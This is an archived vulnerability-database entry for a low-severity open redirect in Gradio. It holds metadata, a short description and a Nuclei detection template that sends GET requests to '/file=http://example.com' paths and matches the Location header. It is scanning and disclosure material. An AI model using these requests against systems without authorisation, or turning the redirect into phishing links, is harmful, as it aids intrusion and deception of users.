---
title: 'gradio-file-redirect: Gradio - Open Redirect'
cve: ''
severity: 低危
type: ''
vendor: gradio
product: Gradio
published: '2026-02-27'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/gradio-file-redirect.yaml
biupoc_url: https://poc.biu.life/ti/mQAMGEkajtWVs3Icupy3hMcbS-uS26aXxFCSWJUmG4q4NrjlypGyus9AjoJ3Ouj2lOb-pna5lEcHLds
references:
- https://github.com/advisories/GHSA-g6c9-f4xm-9j4x
- https://www.tenable.com/plugins/was/114459
- https://pentest-tools.com/vulnerabilities-exploits/gradio-open-redirect_23686
- https://nvd.nist.gov/vuln/detail/cve-2024-8021
- https://github.com/AUTOMATIC1111/stable-diffusion-webui/issues/16715
- https://pentest-tools.com/vulnerabilities-exploits/gradio-open-redirect_23692
- https://github.com/advisories/GHSA-pfjf-5gxr-995x
- https://www.gradio.app/guides/file-access
- https://s4e.io/tools/gradio-open-redirect-cve-2024-4940
- https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/
- https://nvd.nist.gov/vuln/detail/CVE-2024-4940
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.0
- https://cve.imfht.com/poc_detail/5e8e216110d68678cdf4f808529a3e07593b2fe5
---

# gradio-file-redirect: Gradio - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mQAMGEkajtWVs3Icupy3hMcbS-uS26aXxFCSWJUmG4q4NrjlypGyus9AjoJ3Ouj2lOb-pna5lEcHLds) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Gradio
- **收录日期**：2026-02-27
- **PoC 状态**：Public

## 描述

An open redirect vulnerability in Gradio allows attackers to craft malicious URLs that redirect users to external, potentially harmful sites without proper validation.

## PoC

```yaml
id: gradio-file-redirect

info:
  name: Gradio - Open Redirect
  author: neo-ai-engineer,DhiyaneshDk
  severity: low
  description: |
    An open redirect vulnerability in Gradio allows attackers to craft malicious URLs that redirect users to external, potentially harmful sites without proper validation.
  metadata:
    verified: true
    max-request: 2
    fofa-query: "Gradio"
  tags: gradio,redirect,vuln,oos

http:
  - method: GET
    path:
      - "{{BaseURL}}/gradio_api/file=http://example.com"
      - "{{BaseURL}}/file=http://example.com"

    stop-at-first-match: true
    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)(?:[a-zA-Z0-9\-_\.@]*)example\.com\/?(\/|[^.].*)?$'
# digest: 4a0a0047304502206bb24ee9877fa496a94d1aefe4cc8e7fae7a5c2e41ee99f4735655006c131f45022100bc730a2225d51df2c0ddc50f6c1fa38c3e139a0fdae1ea21078c2511c3bf541c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_gradio-file-redirect-gradio-open-redirect.yaml`](../../pocs/2026/2026_gradio-file-redirect-gradio-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/gradio-file-redirect.yaml
- https://github.com/advisories/GHSA-g6c9-f4xm-9j4x
- https://www.tenable.com/plugins/was/114459
- https://pentest-tools.com/vulnerabilities-exploits/gradio-open-redirect_23686
- https://nvd.nist.gov/vuln/detail/cve-2024-8021
- https://github.com/AUTOMATIC1111/stable-diffusion-webui/issues/16715
- https://pentest-tools.com/vulnerabilities-exploits/gradio-open-redirect_23692
- https://github.com/advisories/GHSA-pfjf-5gxr-995x
- https://www.gradio.app/guides/file-access
- https://s4e.io/tools/gradio-open-redirect-cve-2024-4940
- https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/
- https://nvd.nist.gov/vuln/detail/CVE-2024-4940
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.0
- https://cve.imfht.com/poc_detail/5e8e216110d68678cdf4f808529a3e07593b2fe5
